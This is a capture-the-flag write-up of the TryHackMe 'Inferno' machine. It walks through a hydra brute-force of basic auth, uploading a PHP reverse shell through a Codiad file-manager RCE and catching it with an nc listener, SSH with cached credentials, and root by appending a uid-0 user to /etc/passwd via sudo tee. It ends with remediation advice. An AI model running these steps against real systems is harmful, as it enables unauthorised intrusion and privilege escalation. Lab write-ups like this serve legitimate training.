# Inferno - TryHackMe (Medium)

**Techniques:** HTTP basic auth brute-force, Codiad RCE (public exploit),
credential discovery in a cache file, sudo `tee` abuse to add a root user

## Overview

A Dante's Inferno themed box. Nmap shows dozens of open ports, but most are
noise. The real surface is one web app, Codiad, sitting behind HTTP basic
auth. Brute-force the login, drop a shell through a known Codiad RCE, then
pivot off leftover creds in a cache file and a loose sudo rule on `tee` to
get root.

## Recon

```bash
nmap -p- 10.114.152.96
```

Scan returns nearly 70 open ports: Kerberos, LDAP, IRC, Postgres, a bunch
of obscure or ancient services. Mostly decoys. Worth focusing on what
actually looks real: 22 and 80.

```bash
gobuster dir -u http://10.114.152.96 -w /usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt
```

```
inferno        (Status: 401) [Size: 460]
server-status  (Status: 403) [Size: 278]
```

`/inferno` is protected by HTTP basic auth, not a login form.

## Initial Access: Brute-Forcing Basic Auth

Built a small themed wordlist for usernames:

```
admin
inferno
dante
```

```bash
hydra -L users.txt -P ~/Downloads/rockyou.txt 10.114.152.96 http-get /inferno -f
```

```
username: admin
password: [REDACTED]
```

Logging in shows Codiad, a browser-based IDE. Checked the version against
known exploits:

```bash
searchsploit codiad
```

```
Codiad 2.8.4 - Remote Code Execution  | multiple/webapps/50474.txt
```

## Exploitation: Codiad RCE

```bash
searchsploit -m multiple/webapps/50474.txt
```

Codiad's own file manager can write files straight into its web-served
directory tree. Drop a PHP file in there, browse to it, it runs.

Path used:

```
themes/default/filemanager/images/codiad/manifest/files/codiad/example/INF/
```

Steps:
1. In the Codiad file browser, go to that path.
2. Right-click `INF` → New File. Paste in a PHP reverse shell (revshells.com
   works fine), save it.
3. Start a listener:

```bash
nc -lvnp 4444
```

4. Open the file directly in the browser to trigger it:

```
http://10.114.152.96/inferno/themes/default/filemanager/images/codiad/manifest/files/codiad/example/INF/<filename>
```

```
Connection received on 10.114.152.96 44774
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The whole bug boils down to this: Codiad lets any authenticated user write
arbitrary files anywhere inside its served folder, PHP included, no
extension checks. That's RCE on its own.

## Credential Discovery

Poked around the webroot and found a cache file with leftover creds:

```
.download.dat
```

```
dante:[REDACTED]
```

```bash
ssh dante@10.114.152.96
```

## User Flag

```bash
cd /home/dante
cat local.txt
```

```
[REDACTED]
```

## Privilege Escalation: Sudo tee Abuse

```bash
sudo -l
```

```
(root) NOPASSWD: /usr/bin/tee
```

`tee` with no path restriction means root-level write access anywhere.
Append a new user straight into `/etc/passwd`:

```bash
echo 'noro:<hashed-password>:0:0:root:/root:/bin/bash' | sudo /usr/bin/tee -a /etc/passwd
```

```bash
su noro
cat /root/proof.txt
```

```
[REDACTED]
```

`tee` doesn't care what it's writing or where. Unrestricted sudo on it is
basically a root shell with extra steps.

## Root Cause & Remediation

- **Weak basic auth password.** Short and guessable, cracked fast with
  Hydra. Use strong unique passwords and rate-limit auth endpoints.
- **Outdated Codiad with a known RCE.** Keep third-party apps patched.
  Don't expose a full file manager/IDE to untrusted networks unless it's
  actually needed.
- **Credentials cached in a predictable file inside the webroot.** Don't
  persist creds in app cache files. Use env vars or a secrets manager, and
  stop serving dotfiles entirely.
- **Sudo rule on tee with no path restriction.** Any generic file tool
  (tee, cp, dd) under sudo without a locked-down target is full root write
  access. If it has to be delegated, wrap it in a script that validates
  source and destination.
